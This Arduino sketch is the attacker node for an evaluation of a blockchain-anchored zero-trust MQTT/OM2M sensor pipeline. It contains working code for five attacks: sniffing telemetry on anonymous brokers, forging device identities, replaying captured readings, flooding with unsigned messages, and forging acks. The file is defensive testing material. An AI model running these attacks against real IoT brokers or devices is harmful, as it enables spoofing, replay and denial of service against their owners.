// ============================================================================
//  attacker_node.ino - malicious MQTT client for the Sui-OM2M evaluation.
//  Target board: ESP8266 (NodeMCU 1.0 / ESP-12E). No sensors attached.
//
//  PURPOSE. Each scenario is an attack the zero-trust pipeline is meant to
//  DEFEAT. The attacker never holds a registered on-chain identity and never
//  changes on-chain state; the expected outcome of every scenario is that the
//  bridge REJECTS the traffic (or, for E, that a real board ignores the ack).
//
//    A  Unregistered device : valid signature over a key that is NOT in the
//                             on-chain identity registry  -> auth:device_not_registered
//    B  Forged identity     : a genuine device's pk + id captured off the wire,
//                             re-signed with the attacker's key (forgery)
//                                                         -> auth:bad_signature
//    C  Replay              : a captured genuine reading re-published verbatim
//                                        -> auth:stale_epoch / stale_seq, or CSE 409
//    D  Flood / DoS         : high-rate UNSIGNED junk on a telemetry topic
//                                        -> auth:unsigned, rejected before any chain read
//    E  Forged ack (run later): a fake ack on sensors/<id>/ack, signed with the
//                             attacker's key (not a pinned bridge ack key)
//                                        -> the real board rejects it (ack_untrusted_key)
//
//  B, C and E use a GENUINE message captured by subscribing to sensors/+/telemetry
//  (the brokers are anonymous). If nothing has been captured yet, those scenarios
//  wait and say so.
//
//  Libraries (Arduino Library Manager): "Crypto" by Rhys Weatherley (Ed25519,
//  BLAKE2b) and "PubSubClient" by Nick O'Leary. Board: "ESP8266" core.
// ============================================================================
#include <ESP8266WiFi.h>
#include <PubSubClient.h>
#include <Crypto.h>
#include <Ed25519.h>
#include <BLAKE2b.h>

#include "config.h"

// ---- domain tags (must match ../../firmware/esp32_sensor_node/device_key.h) --
static const char SIG_DOMAIN[] = "om2m-esp32-sig-v1";   // + NUL = 18 bytes
static const char ACK_DOMAIN[] = "om2m-esp32-ack-v1";   // + NUL = 18 bytes

// ---- attacker identity (its OWN key, generated fresh every power-up) ---------
static uint8_t  atkPriv[32];
static uint8_t  atkPub[32];
static char     atkPubHex[65];
static char     atkAddrHex[67];     // "0x" + 64 hex

// ---- captured genuine reading (for B / C / E) -------------------------------
static char     capMsg[512];        // the full signed payload, verbatim
static size_t   capLen = 0;
static char     capId[48]  = {0};   // device id parsed from the topic
static char     capPk[65]  = {0};   // "pk" value parsed from the payload
static bool     haveCap = false;

// ---- runtime state ----------------------------------------------------------
static WiFiClient   net;
static PubSubClient mqtt(net);
static char     activeScenario = SCENARIO;
static uint32_t atkEpoch = 1;       // bumped once per power-up section
static uint32_t atkSeq   = 1;
static uint32_t totalMsgs = 0;
static unsigned long nextActionMs = 0;

// forward declarations (Arduino auto-prototyping is unreliable for these)
static const char* memmem_simple(const char* hay, size_t hayLen, const char* needle);

// ---------------------------------------------------------------------------
// helpers
// ---------------------------------------------------------------------------
static void toHex(const uint8_t* in, size_t n, char* out) {
  static const char* H = "0123456789abcdef";
  for (size_t i = 0; i < n; i++) { out[2*i] = H[in[i] >> 4]; out[2*i+1] = H[in[i] & 15]; }
  out[2*n] = 0;
}

// Sui Ed25519 address = blake2b-256(0x00 || pk), hex with a 0x prefix.
static void computeAddr(const uint8_t* pub, char* out67) {
  uint8_t flagged[33];
  flagged[0] = 0x00;
  memcpy(flagged + 1, pub, 32);
  uint8_t h[32];
  BLAKE2b blake;
  blake.reset(32);
  blake.update(flagged, sizeof(flagged));
  blake.finalize(h, sizeof(h));
  out67[0] = '0'; out67[1] = 'x';
  toHex(h, 32, out67 + 2);
}

// Append ,"sig":"<128 hex>"} to a JSON object, signed with the attacker key
// over (domain-with-NUL || body). Returns false if it does not fit.
static bool signWithDomain(char* json, size_t cap, const char* domain, size_t domainLen) {
  size_t n = strlen(json);
  if (n == 0 || json[n-1] != '}') return false;
  if (n + 8 + 128 + 2 >= cap) return false;
  static uint8_t msg[18 + 700];
  if (domainLen + n > sizeof(msg)) return false;
  memcpy(msg, domain, domainLen);               // includes the NUL terminator
  memcpy(msg + domainLen, json, n);
  uint8_t sig[64];
  Ed25519::sign(sig, atkPriv, atkPub, msg, domainLen + n);
  char sigHex[129];
  toHex(sig, 64, sigHex);
  json[n-1] = 0;                                 // drop the closing brace
  size_t m = strlen(json);
  snprintf(json + m, cap - m, ",\"sig\":\"%s\"}", sigHex);
  return true;
}

static void pubTelemetry(const char* id, const char* payload) {
  char topic[96];
  snprintf(topic, sizeof(topic), "%s/%s/telemetry", TOPIC_PREFIX, id);
  bool ok = mqtt.publish(topic, payload);
  totalMsgs++;
  Serial.printf("[tx] %s -> %s (%u bytes)%s\n", topic, ok ? "sent" : "FAILED (buffer?)",
                (unsigned)strlen(payload), ok ? "" : " <-- increase buffer");
}

// ---------------------------------------------------------------------------
// capture genuine readings off the shared broker (for B / C / E)
// ---------------------------------------------------------------------------
static void onMessage(char* topic, byte* payload, unsigned int len) {
  // topic: sensors/<id>/telemetry  ; keep only real signed readings
  if (len == 0 || len >= sizeof(capMsg)) return;
  if (!memmem_simple((const char*)payload, len, "\"sig\":\"")) return;
  // ignore our own forged traffic
  if (memmem_simple((const char*)payload, len, "\"id\":\"" ATTACKER_ID "\"")) return;

  // parse <id> out of sensors/<id>/telemetry
  const char* p = strchr(topic, '/');
  if (!p) return;
  const char* q = strchr(p + 1, '/');
  if (!q) return;
  size_t idLen = q - (p + 1);
  if (idLen == 0 || idLen >= sizeof(capId)) return;

  memcpy(capMsg, payload, len); capMsg[len] = 0; capLen = len;
  memcpy(capId, p + 1, idLen); capId[idLen] = 0;
  // parse the "pk" value
  const char* pk = strstr(capMsg, "\"pk\":\"");
  capPk[0] = 0;
  if (pk) { pk += 6; size_t i = 0; while (i < 64 && pk[i] && pk[i] != '"') { capPk[i] = pk[i]; i++; } capPk[i] = 0; }
  if (!haveCap) Serial.printf("[cap] captured a genuine reading from '%s' (pk %.8s...)\n", capId, capPk);
  haveCap = true;
}

// tiny substring search over a non-terminated buffer
static const char* memmem_simple(const char* hay, size_t hayLen, const char* needle) {
  size_t nl = strlen(needle);
  if (nl == 0 || hayLen < nl) return nullptr;
  for (size_t i = 0; i + nl <= hayLen; i++)
    if (memcmp(hay + i, needle, nl) == 0) return hay + i;
  return nullptr;
}

// ---------------------------------------------------------------------------
// scenarios
// ---------------------------------------------------------------------------
// A: a valid signature over the attacker's own (unregistered) key.
static void scenarioA() {
  char j[512];
  snprintf(j, sizeof(j),
    "{\"v\":2,\"id\":\"%s\",\"pk\":\"%s\",\"epoch\":%lu,\"boot\":\"atk\",\"seq\":%lu,"
    "\"temperature\":21.5,\"humidity\":40.0}",
    ATTACKER_ID, atkPubHex, (unsigned long)atkEpoch, (unsigned long)atkSeq++);
  if (!signWithDomain(j, sizeof(j), SIG_DOMAIN, sizeof(SIG_DOMAIN))) { Serial.println("[A] sign failed"); return; }
  Serial.println("[A] unregistered device -> expect bridge: auth:device_not_registered");
  pubTelemetry(ATTACKER_ID, j);
}

// B: a captured device's pk + id, re-signed with the attacker's key (forgery).
static void scenarioB() {
  if (!haveCap) { Serial.println("[B] waiting to capture a genuine reading on " SNIFF_TOPIC " ..."); return; }
  char j[512];
  snprintf(j, sizeof(j),
    "{\"v\":2,\"id\":\"%s\",\"pk\":\"%s\",\"epoch\":%lu,\"boot\":\"atk\",\"seq\":%lu,"
    "\"temperature\":99.9,\"humidity\":1.0}",
    capId, capPk, (unsigned long)atkEpoch, (unsigned long)atkSeq++);
  // sign with the ATTACKER key; the signature will not verify against capPk.
  if (!signWithDomain(j, sizeof(j), SIG_DOMAIN, sizeof(SIG_DOMAIN))) { Serial.println("[B] sign failed"); return; }
  Serial.printf("[B] forging '%s' (its pk, attacker signature) -> expect bridge: auth:bad_signature\n", capId);
  pubTelemetry(capId, j);
}

// C: replay a captured genuine reading verbatim.
static void scenarioC() {
  if (!haveCap) { Serial.println("[C] waiting to capture a genuine reading on " SNIFF_TOPIC " ..."); return; }
  Serial.printf("[C] replaying a genuine reading from '%s' verbatim -> expect bridge: auth:stale_epoch/stale_seq or CSE 409\n", capId);
  char topic[96];
  snprintf(topic, sizeof(topic), "%s/%s/telemetry", TOPIC_PREFIX, capId);
  mqtt.publish(topic, (const uint8_t*)capMsg, capLen, false);
  totalMsgs++;
}

// D: high-rate unsigned junk.
static void scenarioD() {
  char j[160];
  snprintf(j, sizeof(j), "{\"v\":2,\"id\":\"%s\",\"epoch\":%lu,\"seq\":%lu,\"junk\":\"flood\"}",
           ATTACKER_ID, (unsigned long)atkEpoch, (unsigned long)atkSeq++);
  // no signature on purpose
  if (atkSeq % 20 == 2) Serial.printf("[D] flooding unsigned junk -> expect bridge: auth:unsigned (sent %lu)\n",
                                      (unsigned long)totalMsgs);
  pubTelemetry(ATTACKER_ID, j);
}

// E: a forged ack signed with the attacker's (non-pinned) key.
static void scenarioE() {
  const char* target = haveCap ? capId : TARGET_DEVICE_ID;
  char j[384];
  snprintf(j, sizeof(j),
    "{\"id\":\"%s\",\"epoch\":%lu,\"seq\":%lu,\"node\":\"rpi2\",\"ts\":0,\"apk\":\"%s\"}",
    target, (unsigned long)atkEpoch, (unsigned long)atkSeq++, atkPubHex);
  if (!signWithDomain(j, sizeof(j), ACK_DOMAIN, sizeof(ACK_DOMAIN))) { Serial.println("[E] sign failed"); return; }
  char topic[96];
  snprintf(topic, sizeof(topic), "%s/%s/ack", TOPIC_PREFIX, target);
  bool ok = mqtt.publish(topic, j);
  totalMsgs++;
  Serial.printf("[E] forged ack -> %s %s -> expect VICTIM board: ack rejected (untrusted_key), reading still held\n",
                topic, ok ? "sent" : "FAILED");
}

static unsigned long scenarioInterval() {
  switch (activeScenario) {
    case 'A': case 'a': return A_INTERVAL_MS;
    case 'B': case 'b': return B_INTERVAL_MS;
    case 'C': case 'c': return C_INTERVAL_MS;
    case 'D': case 'd': return D_INTERVAL_MS;
    case 'E': case 'e': return E_INTERVAL_MS;
    default: return 5000UL;
  }
}

static void runScenarioOnce() {
  switch (activeScenario) {
    case 'A': case 'a': scenarioA(); break;
    case 'B': case 'b': scenarioB(); break;
    case 'C': case 'c': scenarioC(); break;
    case 'D': case 'd': scenarioD(); break;
    case 'E': case 'e': scenarioE(); break;
    default: Serial.printf("[?] unknown scenario '%c'\n", activeScenario);
  }
}

// ---------------------------------------------------------------------------
// setup / loop
// ---------------------------------------------------------------------------
static void connectWifi() {
  Serial.printf("[wifi] joining %s ...\n", WIFI_SSID);
  WiFi.mode(WIFI_STA);
  WiFi.begin(WIFI_SSID, WIFI_PASS);
  unsigned long t0 = millis();
  while (WiFi.status() != WL_CONNECTED && millis() - t0 < 30000) { delay(250); Serial.print('.'); }
  Serial.println();
  if (WiFi.status() == WL_CONNECTED) Serial.printf("[wifi] %s\n", WiFi.localIP().toString().c_str());
  else Serial.println("[wifi] FAILED (will retry)");
}

static void connectMqtt() {
  mqtt.setServer(BROKER_HOST, BROKER_PORT);
  mqtt.setBufferSize(1024);            // readings + sig exceed the 256 default
  mqtt.setCallback(onMessage);
  while (!mqtt.connected() && WiFi.status() == WL_CONNECTED) {
    Serial.printf("[mqtt] connecting to %s:%d as '%s' ...\n", BROKER_HOST, BROKER_PORT, ATTACKER_ID);
    const char* u = strlen(MQTT_USER) ? MQTT_USER : nullptr;
    const char* p = strlen(MQTT_PASS) ? MQTT_PASS : nullptr;
    if (mqtt.connect(ATTACKER_ID, u, p)) {
      Serial.println("[mqtt] connected");
      mqtt.subscribe(SNIFF_TOPIC, 0);  // capture genuine readings for B/C/E
      Serial.println("[mqtt] subscribed to " SNIFF_TOPIC " (capturing genuine readings)");
    } else {
      Serial.printf("[mqtt] failed rc=%d; retry in 2s\n", mqtt.state());
      delay(2000);
    }
  }
}

static void printBanner() {
  Serial.println();
  Serial.println("==================================================================");
  Serial.println(" Sui-OM2M ATTACKER NODE (ESP8266) - evaluation use only");
  Serial.printf ("  fw=%s  active scenario=%c\n", FW_VERSION, activeScenario);
  Serial.printf ("  attacker pk   = %s\n", atkPubHex);
  Serial.printf ("  attacker addr = %s  (NOT registered on chain)\n", atkAddrHex);
  Serial.println("  switch scenario live: send a / b / c / d / e then Enter");
  Serial.println("    A unregistered  B forged-id  C replay  D flood  E forged-ack");
  Serial.println("==================================================================");
}

void setup() {
  Serial.begin(115200);
  delay(300);
  // Seed the attacker's Ed25519 key from the ESP8266 hardware RNG. Any 32-byte
  // seed is a valid Ed25519 private key (clamped internally on sign). The key
  // only needs to be unregistered, which any fresh key is.
  for (size_t i = 0; i < sizeof(atkPriv); i++) { atkPriv[i] = (uint8_t)(RANDOM_REG32 & 0xFF); delayMicroseconds(1); }
  Ed25519::derivePublicKey(atkPub, atkPriv);
  toHex(atkPub, 32, atkPubHex);
  computeAddr(atkPub, atkAddrHex);
  printBanner();
  connectWifi();
  connectMqtt();
  nextActionMs = millis() + 1000;
}

void loop() {
  if (WiFi.status() != WL_CONNECTED) connectWifi();
  if (!mqtt.connected()) connectMqtt();
  mqtt.loop();

  // live scenario switch over serial
  while (Serial.available()) {
    char c = Serial.read();
    if (strchr("AaBbCcDdEe", c)) {
      activeScenario = c;
      atkSeq = 1;
      Serial.printf("\n[switch] active scenario = %c\n", activeScenario);
    }
  }

  if (MAX_TOTAL_MSGS && totalMsgs >= MAX_TOTAL_MSGS) {
    static bool said = false;
    if (!said) { Serial.printf("[stop] message cap %lu reached; reboot to continue\n", (unsigned long)MAX_TOTAL_MSGS); said = true; }
    return;
  }

  if (millis() >= nextActionMs) {
    runScenarioOnce();
    nextActionMs = millis() + scenarioInterval();
  }
}
